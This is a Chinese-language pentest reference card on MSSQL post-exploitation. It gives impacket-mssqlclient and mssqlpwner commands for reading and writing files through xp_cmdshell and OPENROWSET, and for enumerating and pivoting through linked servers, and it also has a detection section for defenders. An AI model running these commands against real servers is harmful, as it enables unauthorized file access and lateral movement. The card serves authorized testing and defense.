# MSSQL 文件读取与链接服务器（R-DB-17）

- 服务：MSSQL（SQL Server） ｜ 端口：1433/tcp（自定义 `<PORT>`） ｜ 动作：文件读取/写入、链接服务器枚举与跳转 ｜ 工具：`impacket-mssqlclient`、`mssqlpwner` ｜ 适用系统与版本：SQL Server 2012+（`OPENROWSET`、`sp_linkedservers`、`OPENQUERY`）、Impacket 0.13.x、mssqlpwner ｜ 前提：已能连上 MSSQL 且有 `sysadmin`（或 `BULK INSERT`/`OPENROWSET`/`xp_cmdshell` 所需权限）；见 [MSSQL连接.md](MSSQL连接.md) ｜ 占位符：`<TARGET_IP>`、`<DOMAIN>`、`<USER>`、`<PASS>`、`<PATH>`、`<LINKED_SERVER>` ｜ 证据状态：文档核对

## 文件读取面（文档核对）

`impacket-mssqlclient '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' -command "EXEC xp_cmdshell 'type <PATH>';"`
条件：`xp_cmdshell` 已开启（见 [MSSQL命令执行.md](MSSQL命令执行.md)）；最直接的文件读取方式。
作用：用 `type` 输出目标文件内容，受 SQL Server 服务账户的文件权限限制。
`impacket-mssqlclient '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' -command "SELECT * FROM OPENROWSET(BULK '<PATH>', SINGLE_CLOB) AS f;"`
条件：有「批量操作管理」权限（`sysadmin` 或 `bulkadmin` 角色），文件在 SQL Server 可访问路径下。
作用：`OPENROWSET(BULK ...)` 是官方批量读文件方式，`SINGLE_CLOB` 把整个文本文件作为单行单列的大字符列读回。
`impacket-mssqlclient '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' -command "EXEC xp_cmdshell 'echo test > <PATH>';"`
条件：`xp_cmdshell` 已开启且服务账户对目标目录有写权限时使用，仅限授权测试。
作用：用 `echo` 重定向写文件，验证写入能力与目录权限。

- `OPENROWSET(BULK ...)` 需要「批量操作管理」权限（`sysadmin` 或 `bulkadmin` 角色），路径以 SQL Server 服务账户权限检查。
- 默认 `Ad Hoc Distributed Queries` 关闭；`OPENROWSET` 走 OLE DB 提供程序（如 `SQLNCLI`/`MSOLEDBSQL`）查询远程数据或用 `Microsoft.ACE.OLEDB` 读 Excel 时，需要 `sp_configure 'Ad Hoc Distributed Queries', 1; RECONFIGURE;`。
- 文件内容读取受 SQL Server 服务账户权限限制：无权访问的路径返回 `Operating system error code 5(Access is denied.)`。

## 链接服务器（文档核对）

`impacket-mssqlclient '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' -command "EXEC sp_linkedservers; EXEC sp_helplinkedsrvlogin;"`
条件：已登录 SQL 会话，枚举已有链接服务器时使用。
作用：`sp_linkedservers` 列出链接服务器，`sp_helplinkedsrvlogin` 列出其登录映射。
`impacket-mssqlclient '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' -command "SELECT s.name AS linked, l.remote_name, l.uses_self_credential, l.local_principal FROM sys.linked_logins l JOIN sys.servers s ON s.server_id=l.server_id;"`
条件：需要确认链接服务器是否以当前登录身份（自模拟）出站时使用。
作用：联查 `sys.linked_logins` 与 `sys.servers`，`uses_self_credential=1` 表示以当前登录身份出站。
`impacket-mssqlclient '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' -command "SELECT * FROM OPENQUERY(<LINKED_SERVER>, 'SELECT 1');"`
条件：已知链接服务器名，验证能否经它执行远程查询时使用。
作用：`OPENQUERY` 把查询原样发给链接服务器执行，四部分名写法为 `server.db.schema.table`。
`impacket-mssqlclient '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' -command "SELECT name, data_source, provider FROM sys.servers;"`
条件：需要确认实例配置了哪些链接服务器及其 OLE DB 提供程序与数据源时使用。
作用：`sys.servers` 保存链接服务器定义，`data_source`/`provider` 可判断是否允许数据访问。
`impacket-mssqlclient '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' -command "EXEC sp_addlinkedserver @server='X', @srvproduct='', @provider='SQLNCLI', @datasrc='<TARGET_IP>';"`
条件：需要 `sysadmin` 或 `ALTER ANY LINKED SERVER` 权限；仅限授权测试。
作用：`sp_addlinkedserver` 新建链接服务器，`@provider` 指定 OLE DB 提供程序，`@datasrc` 指定目标地址。
`mssqlpwner '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' enumerate`
条件：已安装 mssqlpwner 且凭据可用时使用，做初始枚举。
作用：按模块流程枚举实例、登录与角色信息。
`mssqlpwner '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' get-link-server-list`
条件：需要快速列出链接服务器时使用。
作用：调用链接服务器枚举模块，输出链接服务器清单。
`mssqlpwner '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' get-adsi-provider-list`
条件：需要查看可利用的 ADSI 提供程序时使用。
作用：调用 ADSI provider 枚举模块。
`mssqlpwner '<DOMAIN>/<USER>:<PASS>@<TARGET_IP>' get-chain-list`
条件：需要查看可用的链接链（chain）时使用。
作用：调用链路枚举模块，输出可跳转的链路清单。

`mssqlpwner -h` 列出的模块：`enumerate`、`set-chain`、`rev2self`、`get-rev2self-queries`、`get-chain-list`、`get-link-server-list`、`get-adsi-provider-list`、`set-link-server`、`exec`、`ntlm-relay`、`custom-asm`、`inject-custom-asm`、`direct-query`、`retrieve-password`、`interactive`、`brute`。判读：链接服务器是横向移动的跳板——`OPENQUERY` 到下一跳、`EXEC (...) AT <LINKED_SERVER>` 在远程实例上执行 SQL（类似 RPC）；`uses_self_credential=1` 时以当前登录身份出站。

## 预期输出与失败分支（文档核对）

- `Msg 15281: SQL Server blocked access to ... 'OpenRowset/OpenDatasource'` → 需要 `sp_configure 'Ad Hoc Distributed Queries', 1; RECONFIGURE`。
- `Msg 4861: Cannot bulk load because the file "..." could not be opened` → 路径错或 SQL Server 服务账户无权读该文件。
- `Msg 7202: Could not find server '...' in sys.servers` → 链接服务器不存在或名字拼错（用 `sp_linkedservers` 确认）。
- `Msg 18456: Login failed for user`（经链接服务器）→ 登录映射/口令失败；看 `sp_helplinkedsrvlogin` 的 `uses_self_credential`。
- `Msg 15247: User does not have permission` → 缺 `sysadmin` 或 `ALTER ANY LINKED SERVER`。
- `The OLE DB provider "SQLNCLI11" for linked server ... reported an error` → 提供程序未注册或 32/64 位不匹配。

## 对应检测观测（可执行观测）

`SELECT s.server_id, s.name, s.product, s.provider, s.data_source FROM sys.servers s WHERE s.is_linked=1;`
条件：在 SQL 会话中做基线巡检，确认已配置的链接服务器。
作用：`is_linked=1` 过滤出链接服务器，输出产品、提供程序与数据源。
`SELECT l.local_principal, l.remote_name, l.uses_self_credential FROM sys.linked_logins l;`
条件：核查链接服务器的登录映射是否有异常自模拟时使用。
作用：列出本地主体、远端登录名与是否使用自身凭据。
`SELECT * FROM sys.dm_exec_connections WHERE net_transport IS NOT NULL;`
条件：需要查看当前连接使用的网络传输时使用（需相应 DMV 权限）。
作用：`net_transport` 区分 TCP/Shared Memory 等连接方式，辅助判断连接来源。

- 链接服务器提供程序与数据源外连会走网络（SQL Server 出站连接），可用 EDR 观察 `sqlservr.exe` 的对外 TCP。
- `OPENROWSET(BULK ...)` 在 SQL Server Audit 的 `SCHEMA_OBJECT_ACCESS_GROUP` 中作为语句审计可见。
- SQL Server 默认跟踪/Extended Events 记录 `sp_addlinkedserver` 类配置变更与 `OPENQUERY` 期间的 `SQL:BatchCompleted`。

## 来源与许可

- 命令与选项来自 SQL Server 官方文档（`OPENROWSET`、`sp_linkedservers`、`sp_helplinkedsrvlogin`、`sys.servers`）与 Impacket 0.13.x `impacket-mssqlclient -h`、`mssqlpwner -h` 核对输出；Impacket 为 BSD-3-Clause，mssqlpwner 见其仓库许可。
- 本卡未做服务端实测，证据状态为文档核对。
